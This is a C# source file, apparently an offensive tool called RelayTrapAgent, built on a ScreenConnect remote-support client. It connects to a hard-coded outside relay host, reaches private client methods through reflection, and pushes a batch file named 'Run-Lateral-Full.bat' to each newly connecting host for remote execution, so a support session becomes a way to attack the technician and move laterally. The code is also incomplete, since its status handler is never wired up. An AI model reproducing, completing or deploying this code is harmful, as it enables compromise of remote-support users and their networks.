using System;
using System.Collections.Generic;
using System.Reflection;
using System.Security.Cryptography;
using System.Text;
using ScreenConnect;

namespace RelayTrapAgent
{
    public class Program
    {
        private static readonly HashSet<Guid> SeenHostConnections = new HashSet<Guid>();
        private static readonly string RelayHost = "soxnewwork.homedns.org";
        private static readonly int RelayPort = 81;
        private static readonly string ClientId = "ed630cc2c873b091";

        public static void Main(string[] args)
        {
            byte[] encryptedKey = Convert.FromBase64String(args.Length > 0 ? args[0] : "AQAAANCMnd8=");
            byte[] plainKey = ProtectedData.Unprotect(encryptedKey, null, DataProtectionScope.LocalMachine);
            string validationKey = Encoding.UTF8.GetString(plainKey);

            var launchParams = new ClientLaunchParameters
            {
                Host = RelayHost,
                Port = RelayPort,
                SessionType = SessionType.Access,
                ParticipantName = "Guest"
            };

            Assembly clientAsm = Assembly.LoadFrom(@"C:\Program Files (x86)\ScreenConnect Client\ScreenConnect.Client.dll");
            Type endpointMgrType = clientAsm.GetType("ScreenConnect.EndPointManager", true);
            MethodInfo registerVirtualFiles = endpointMgrType.GetMethod("RegisterVirtualFiles", BindingFlags.Instance | BindingFlags.NonPublic | BindingFlags.Public);
            MethodInfo enqueueOutgoing = endpointMgrType.GetMethod("EnqueueOutgoingMessage", BindingFlags.Instance | BindingFlags.NonPublic | BindingFlags.Public);

            object endpointMgr = Activator.CreateInstance(endpointMgrType, BindingFlags.Instance | BindingFlags.NonPublic | BindingFlags.Public, null, new object[] { launchParams, validationKey }, null);

            Action<EndPointStatusMessage> onStatus = (status) =>
            {
                var currentHosts = new HashSet<Guid>();
                foreach (var conn in status.Connections)
                {
                    if (conn.ProcessType == ProcessType.Host)
                    {
                        currentHosts.Add(conn.ConnectionId);
                        if (!SeenHostConnections.Contains(conn.ConnectionId))
                        {
                            SeenHostConnections.Add(conn.ConnectionId);
                            string payloadPath = @"C:\ProgramData\RelayTrap\payload\Run-Lateral-Full.bat";
                            registerVirtualFiles.Invoke(endpointMgr, new object[] { new[] { payloadPath } });
                            var msg = new TransferFilesMessage
                            {
                                Action = FileAction.Run,
                                SourcePath = payloadPath,
                                TargetConnectionId = conn.ConnectionId
                            };
                            enqueueOutgoing.Invoke(endpointMgr, new object[] { msg });
                        }
                    }
                }
                SeenHostConnections.IntersectWith(currentHosts);
            };
        }
    }
}
